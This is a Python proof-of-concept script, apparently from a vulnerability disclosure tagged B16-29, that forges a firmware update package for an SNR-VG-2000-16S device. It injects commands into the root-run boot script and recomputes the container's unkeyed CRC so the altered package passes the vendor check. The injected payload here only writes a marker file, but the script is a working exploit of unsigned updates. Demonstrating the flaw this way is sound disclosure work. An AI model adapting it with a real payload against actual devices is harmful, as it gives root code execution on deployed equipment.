#!/usr/bin/env python3
"""mkpoc.py <vendor tar.gz> <output dir>   — build the forged update package for B16-29.

Starting from the genuine vendor package (SNR-VG-2000-16S, 79831123.tar.gz), exactly ONE member of
the inner snrpkgark.ldf container is changed: the boot script rc.start gets three lines (a marker
written as root) right after the shebang. Everything else is byte-identical: the XML manifest
(both copies), the installer `upgrade`, startapp, the application `firmware`, `web`, `d_remote`.
The container header (length at +0x00, CRC-16/XMODEM at +0x18) is re-stamped the way the vendor
tool does; that unkeyed CRC is the only integrity value of the container format.

outer: tar.gz { package, snrpkgark.ldf }
ldf  : 0x30-byte header (big-endian words) + gzip(tar of the 42 package files)
"""
import gzip, hashlib, io, struct, sys, tarfile

MARK = ('# --- B16-29 PoC: injected by the attacker into the unsigned update package ---\n'
        'echo "B16-29 PoC: attacker-controlled /flash/etc/rc.start running as uid=$(id -u) user=$(whoami)'
        ' uptime=$(cut -d\' \' -f1 /proc/uptime)" >> /backup/apps/poc_marker.txt\n'
        '# --- end B16-29 PoC ---\n')


def crc16_xmodem(b):
    crc = 0
    for c in b:
        crc ^= c << 8
        for _ in range(8):
            crc = ((crc << 1) ^ 0x1021) & 0xffff if crc & 0x8000 else (crc << 1) & 0xffff
    return crc


def sha(b):
    return hashlib.sha256(b).hexdigest()


vendor, out = sys.argv[1], sys.argv[2]
import os
os.makedirs(out, exist_ok=True)
with tarfile.open(vendor, 'r:gz') as t:
    manifest = t.extractfile('package').read()
    ldf = t.extractfile('snrpkgark.ldf').read()
hdr = bytearray(ldf[:0x30])
payload = gzip.decompress(ldf[0x30:])   # CRC at +0x18 covers ldf[0x30:] itself (the gzip stream)
w = struct.unpack('>12I', bytes(hdr))
assert crc16_xmodem(ldf[0x30:]) == w[6], 'vendor container CRC mismatch'
assert w[0] == len(ldf) - 0x30   # +0x00 is the length of the stored gzip stream

src = tarfile.open(fileobj=io.BytesIO(payload), mode='r:')
members = src.getmembers()
buf = io.BytesIO()
dst = tarfile.open(fileobj=buf, mode='w', format=tarfile.GNU_FORMAT)
changed, same = [], []
for m in members:
    data = src.extractfile(m).read()
    if m.name == 'rc.start':
        assert data.startswith(b'#!/bin/sh\n')
        new = data.replace(b'#!/bin/sh\n', b'#!/bin/sh\n' + MARK.encode(), 1)
        changed.append((m.name, sha(data), sha(new)))
        data = new
    else:
        same.append(m.name)
    n = tarfile.TarInfo(m.name)
    n.size, n.mode, n.uid, n.gid, n.mtime = len(data), m.mode, 0, 0, m.mtime
    n.type = tarfile.REGTYPE
    dst.addfile(n, io.BytesIO(data))
dst.close()
new_tar = buf.getvalue()
new_payload = gzip.compress(new_tar, 6, mtime=0)

new_hdr = bytearray(hdr)
struct.pack_into('>I', new_hdr, 0x00, len(new_payload))           # +0x00 length (as in the vendor file)
struct.pack_into('>I', new_hdr, 0x18, crc16_xmodem(new_payload))  # +0x18 CRC-16/XMODEM
new_ldf = bytes(new_hdr) + new_payload

outer = io.BytesIO()
with tarfile.open(fileobj=outer, mode='w:gz', compresslevel=6, format=tarfile.GNU_FORMAT) as t:
    for name, data in (('package', manifest), ('snrpkgark.ldf', new_ldf)):
        ti = tarfile.TarInfo(name)
        ti.size, ti.mtime = len(data), 0
        t.addfile(ti, io.BytesIO(data))

poc = outer.getvalue()
open(out + '/poc.tar.gz', 'wb').write(poc)
open(out + '/snrpkgark.ldf', 'wb').write(new_ldf)
print('members in inner tar: %d (changed: %s)' % (len(members), ', '.join(c[0] for c in changed)))
print('unchanged members: %d' % len(same))
for name, a, b in changed:
    print('  %-8s vendor sha256 %s' % (name, a))
    print('  %-8s forged sha256 %s' % (name, b))
print('vendor  outer sha256 %s (%d bytes)' % (sha(open(vendor, 'rb').read()), len(open(vendor, 'rb').read())))
print('forged  outer sha256 %s (%d bytes)' % (sha(poc), len(poc)))
print('vendor  snrpkgark.ldf sha256 %s  crc16=0x%04x len=0x%x' % (sha(ldf), w[6], w[0]))
print('forged  snrpkgark.ldf sha256 %s  crc16=0x%04x len=0x%x' % (sha(new_ldf), crc16_xmodem(new_payload), len(new_payload)))
